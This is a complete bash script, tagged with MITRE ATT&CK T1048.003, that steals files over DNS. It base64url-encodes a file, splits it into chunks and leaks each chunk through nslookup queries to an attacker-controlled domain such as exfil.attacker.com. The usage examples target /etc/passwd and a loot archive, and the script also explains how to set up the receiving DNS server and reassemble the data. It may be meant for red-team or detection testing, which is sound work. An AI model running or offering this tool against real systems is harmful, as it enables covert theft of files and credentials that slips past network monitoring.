#!/usr/bin/env bash
# ATT&CK: T1048.003 - Exfiltration Over Alternative Protocol: Exfiltration Over DNS
set -euo pipefail

GREEN='\e[32m'; YELLOW='\e[33m'; RED='\e[31m'; RESET='\e[0m'

DEFAULT_CHUNK=45
DEFAULT_DELAY=0

usage() {
    cat >&2 <<EOF
Usage: $(basename "$0") [options] <file> <domain>

  <file>      File to exfiltrate
  <domain>    Attacker-controlled domain (e.g. exfil.attacker.com)
              Each chunk is sent as: <chunk>.<seq>-<total>.<domain>

Options:
  -s <server>   DNS server to query (default: system resolver)
  -c <size>     Chunk size in characters (default: $DEFAULT_CHUNK)
  -r <secs>     Delay between queries (default: $DEFAULT_DELAY)
  -h            Show this help

Receiver setup (on attacker's DNS server):
  Log all incoming queries — each label before your domain is a data chunk.
  Reassembly: collect all chunks ordered by <seq>, base64-decode the concatenation.

  With dnscat2, tcpdump, or simply: tcpdump -i eth0 -n udp port 53

Examples:
  $(basename "$0") /etc/passwd exfil.attacker.com
  $(basename "$0") -s 8.8.8.8 -r 1 secret.txt exfil.attacker.com
  $(basename "$0") -c 30 /tmp/loot.tar.gz exfil.attacker.com
EOF
    exit 1
}

CHUNK_SIZE=$DEFAULT_CHUNK
DELAY=$DEFAULT_DELAY
DNS_SERVER=""

while getopts ":s:c:r:h" opt; do
    case $opt in
        s) DNS_SERVER=$OPTARG ;;
        c) CHUNK_SIZE=$OPTARG ;;
        r) DELAY=$OPTARG ;;
        h) usage ;;
        :) echo -e "${RED}[-] Option -$OPTARG requires an argument${RESET}" >&2; usage ;;
        \?) echo -e "${RED}[-] Unknown option: -$OPTARG${RESET}" >&2; usage ;;
    esac
done
shift $((OPTIND - 1))

[[ $# -eq 2 ]] || usage
FILE=$1
DOMAIN=$2

[[ -f "$FILE" ]] || { echo -e "${RED}[-] File not found: $FILE${RESET}" >&2; exit 2; }
command -v nslookup &>/dev/null || { echo -e "${RED}[-] nslookup not available${RESET}" >&2; exit 2; }

# Base64url encode (RFC 4648) — replaces + and / to make DNS label safe
encoded=$(base64 -w0 "$FILE" | tr '+/' '-_')
total_len=${#encoded}
chunks=()

for ((i = 0; i < total_len; i += CHUNK_SIZE)); do
    chunks+=("${encoded:$i:$CHUNK_SIZE}")
done

total=${#chunks[@]}
echo -e "${YELLOW}[*] Exfiltrating $FILE via DNS${RESET}"
echo -e "${YELLOW}[*] Encoded size: $total_len chars — $total chunks of ~$CHUNK_SIZE${RESET}"
echo -e "${YELLOW}[*] Domain: *.$DOMAIN${RESET}\n"

for ((seq = 0; seq < total; seq++)); do
    chunk=${chunks[$seq]}
    label="${chunk}.${seq}-${total}.${DOMAIN}"
    printf "\r${YELLOW}[*] %d/%d${RESET}  " "$((seq + 1))" "$total"

    if [[ -n "$DNS_SERVER" ]]; then
        nslookup "$label" "$DNS_SERVER" &>/dev/null || true
    else
        nslookup "$label" &>/dev/null || true
    fi

    sleep "$DELAY"
done

printf "\r%-60s\r" ""
echo -e "${GREEN}[+] Exfiltration complete — $total queries sent${RESET}"
echo -e "${YELLOW}[*] Reassemble on receiver:${RESET}"
echo -e "    grep '$DOMAIN' dns.log | grep -oP '[^ ]+\\.${DOMAIN//./\\\\.}' | sort -t. -k2 -n | grep -oP '^[^.]+' | tr -d '\\n' | tr -- '-_' '+/' | base64 -d > recovered_file"
